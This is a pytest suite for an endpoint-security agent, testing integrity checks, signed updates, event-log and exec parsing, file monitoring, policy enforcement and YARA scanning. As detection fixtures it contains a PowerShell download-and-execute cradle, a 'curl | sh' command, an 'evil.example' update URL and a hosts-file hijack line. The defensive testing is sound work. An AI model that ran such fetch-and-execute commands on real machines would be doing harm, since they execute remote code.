"""Phases 37-44 and 57 (agent): integrity, updates, event channels, proc connector,
macOS parsing, FIM, governor, policy, inventory."""

from __future__ import annotations

import base64
import hashlib
import json
import struct
from pathlib import Path

import pytest

from tecxe_agent import fim, governor, integrity, inventory, policy, updater
from tecxe_agent.platforms.linux import proc_connector
from tecxe_agent.platforms.macos import parse_eslogger_exec
from tecxe_agent.platforms.windows import eventlog

# ------------------------------------------------------------------ 37


def test_integrity_detects_changed_file(tmp_path: Path) -> None:
    (tmp_path / "a.py").write_text("x = 1")
    mon = integrity.IntegrityMonitor(root=tmp_path)
    assert mon.check(force=True)["status"] == "ok"
    (tmp_path / "a.py").write_text("x = 2  # tampered")
    status = mon.check(force=True)
    assert status["status"] == "tampered" and status["changed_files"] == ["a.py"]


def test_integrity_detects_external_config_edit(tmp_path: Path) -> None:
    cfg = tmp_path / "agent.json"
    cfg.write_text("{}")
    (tmp_path / "pkg").mkdir()
    mon = integrity.IntegrityMonitor(config_path=cfg, root=tmp_path / "pkg")
    cfg.write_text('{"server_url": "http://evil"}')
    assert mon.check(force=True)["status"] == "config_changed"


# ------------------------------------------------------------------ 38


def _signed_manifest(**overrides):  # type: ignore[no-untyped-def]
    pytest.importorskip("cryptography")
    from cryptography.hazmat.primitives.asymmetric.ed25519 import Ed25519PrivateKey
    from cryptography.hazmat.primitives.serialization import Encoding, PublicFormat

    key = Ed25519PrivateKey.generate()
    pkg = b"wheel-bytes"
    manifest = {
        "version": "0.2.0",
        "sha256": hashlib.sha256(pkg).hexdigest(),
        "size": len(pkg),
        "url": "/api/v1/agent/update/package",
        "rollout_percent": 100,
        "min_agent_version": "0.1.0",
        **overrides,
    }
    manifest["signature"] = base64.b64encode(key.sign(updater.canonical_body(manifest))).decode()
    pub = base64.b64encode(key.public_key().public_bytes(Encoding.Raw, PublicFormat.Raw)).decode()
    return manifest, pub, pkg


def test_update_signature_and_staging(tmp_path: Path) -> None:
    manifest, pub, pkg = _signed_manifest()
    decision = updater.decide(manifest, current_version="0.1.0", device_id="dev", public_key_b64=pub)
    assert decision.should_update
    staged = updater.stage_package(manifest, pkg, tmp_path, "0.1.0")
    assert staged.read_bytes() == pkg
    marker = json.loads((tmp_path / "updates" / "pending.json").read_text())
    assert marker["rollback_candidate"] == "0.1.0"


def test_update_rejects_tampered_manifest(tmp_path: Path) -> None:
    manifest, pub, pkg = _signed_manifest()
    manifest["url"] = "https://evil.example/x.whl"
    with pytest.raises(updater.UpdateError):
        updater.decide(manifest, current_version="0.1.0", device_id="d", public_key_b64=pub)
    good, pub2, pkg2 = _signed_manifest()
    with pytest.raises(updater.UpdateError):
        updater.stage_package(good, pkg2 + b"x", tmp_path, "0.1.0")


def test_update_rollout_ring() -> None:
    manifest, pub, _ = _signed_manifest(rollout_percent=0)
    assert not updater.decide(manifest, current_version="0.1.0", device_id="d", public_key_b64=pub).should_update
    assert not updater.decide({}, current_version="0.1.0", device_id="d", public_key_b64="").should_update
    assert updater.is_newer("0.10.0", "0.9.9")


# ------------------------------------------------------------------ 39

_SYSMON_XML = """<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>
<EventID>1</EventID><EventRecordID>42</EventRecordID><TimeCreated SystemTime='2026-12-18T10:00:00.000Z'/>
</System><EventData><Data Name='Image'>C:\\Windows\\System32\\cmd.exe</Data>
<Data Name='CommandLine'>cmd /c whoami</Data><Data Name='ProcessId'>1234</Data>
<Data Name='Hashes'>SHA256=ABCDEF,MD5=0123</Data></EventData></Event>"""


def test_event_channel_parse_and_normalize() -> None:
    recs = eventlog.parse_events(_SYSMON_XML)
    assert recs[0]["record_id"] == 42 and recs[0]["event_id"] == 1
    payload = eventlog.normalize(recs[0]["data"])
    assert payload["name"] == "cmd.exe" and payload["pid"] == 1234 and payload["sha256"] == "abcdef"


def test_script_block_indicator() -> None:
    payload = eventlog.normalize({"ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('x')"})
    assert payload["indicators"] == ["suspicious_script_block"]


# ------------------------------------------------------------------ 40


def test_proc_connector_parses_exec() -> None:
    cn = struct.pack("=IIIIHH", 1, 1, 0, 0, 40, 0)
    ev = struct.pack("=IIQ", proc_connector.PROC_EVENT_EXEC, 0, 0) + struct.pack("=II", 4321, 4321)
    body = cn + ev
    msg = struct.pack("=IHHII", 16 + len(body), 3, 0, 0, 0) + body
    assert proc_connector.parse_exec_pids(msg) == [4321]
    assert len(proc_connector.build_subscribe_message(1)) == 16 + 20 + 4


# ------------------------------------------------------------------ 41


def test_eslogger_exec_parse() -> None:
    line = json.dumps(
        {
            "process": {"audit_token": {"pid": 1}},
            "event": {
                "exec": {
                    "args": ["/bin/zsh", "-c", "curl http://x | sh"],
                    "target": {"executable": {"path": "/bin/zsh"}, "audit_token": {"pid": 77, "euid": 501}},
                }
            },
        }
    )
    payload = parse_eslogger_exec(line)
    assert payload and payload["pid"] == 77 and payload["name"] == "zsh" and payload["ppid"] == 1
    assert parse_eslogger_exec("not json") is None


# ------------------------------------------------------------------ 42


def test_fim_reports_before_after_and_persists(tmp_path: Path) -> None:
    target = tmp_path / "hosts"
    target.write_text("127.0.0.1 localhost\n")
    state = tmp_path / "state"
    mon = fim.CriticalFileMonitor([str(target)], state)
    assert mon.poll() == []
    target.write_text("127.0.0.1 localhost\n1.2.3.4 bank.example\n")
    # A new monitor (agent restart) still sees the change via the persisted baseline.
    events = fim.CriticalFileMonitor([str(target)], state).poll()
    assert len(events) == 1
    p = events[0]["payload"]
    assert events[0]["event_type"] == "file.integrity_changed" and p["change"] == "modified"
    assert p["sha256_before"] != p["sha256_after"]


# ------------------------------------------------------------------ 43


def test_governor_backpressure_and_recovery() -> None:
    g = governor.ResourceGovernor(cpu_budget_percent=5, memory_budget_mb=100)
    assert g.update(50, 10) == 1 and g.interval_multiplier() == 2.0
    assert g.update(50, 10) == 2 and not g.allows("fim") and g.allows("processes")
    for _ in range(governor.RECOVERY_SAMPLES):
        g.update(1, 10)
    assert g.level == 1


# ------------------------------------------------------------------ 44


def test_policy_cache_and_enforcement(tmp_path: Path) -> None:
    store = policy.PolicyStore(tmp_path)
    ev = {"event_type": "process.started", "payload": {"name": "x.exe", "indicators": ["lolbin_download"]}}
    assert store.enforcement_decision(ev) is None  # off by default
    assert store.update({"version": 2, "local_enforcement": {"enabled": True, "block_indicators": ["lolbin_download", "made_up"]}})
    assert store.enforcement_decision(ev) == "lolbin_download"
    # Survives restart (offline) and refuses older versions.
    again = policy.PolicyStore(tmp_path)
    assert again.version == 2 and not again.update({"version": 1})
    # Non-enforceable indicators are never acted on even if the policy lists them.
    assert again.enforcement_decision({"event_type": "process.started", "payload": {"indicators": ["made_up"]}}) is None
    again.policy["exclusions"] = {"process_names": ["x.exe"], "paths": []}
    assert again.enforcement_decision(ev) is None


# ------------------------------------------------------------------ 57


def test_inventory_chunks_fit_payload_limit() -> None:
    items = [{"name": f"pkg{i}" * 5, "version": "1.2.3-ubuntu1", "vendor": "v", "ecosystem": "Debian"} for i in range(500)]
    events = inventory.inventory_events(items)
    assert len(events) == -(-500 // inventory.CHUNK)
    assert {e["payload"]["snapshot_id"] for e in events}.__len__() == 1


# ------------------------------------------------------------------ 46
def test_yara_scanner_without_and_with_engine(tmp_path: Path, monkeypatch) -> None:  # type: ignore[no-untyped-def]
    from types import SimpleNamespace

    from tecxe_agent import yara_scan

    monkeypatch.setitem(__import__("sys").modules, "yara", None)
    assert yara_scan.YaraScanner().status() == "unavailable"

    target = tmp_path / "evil.exe"
    target.write_bytes(b"MZ...EVILMARKER...")

    class FakeRules:
        def match(self, path, timeout):  # type: ignore[no-untyped-def]
            return [SimpleNamespace(rule="Evil_Marker")] if b"EVILMARKER" in Path(path).read_bytes() else []

    fake = SimpleNamespace(compile=lambda source: FakeRules())
    monkeypatch.setitem(__import__("sys").modules, "yara", fake)
    scanner = yara_scan.YaraScanner()
    assert scanner.status() == "disabled"
    assert scanner.load('rule Evil_Marker { strings: $a = "EVILMARKER" condition: $a }')
    env = {"event_type": "process.started", "payload": {"exe": str(target)}}
    scanner.annotate(env)
    assert env["payload"]["yara_matches"] == ["Evil_Marker"] and "yara_match" in env["payload"]["indicators"]
    assert scanner.load("") is False and scanner.status() == "disabled"
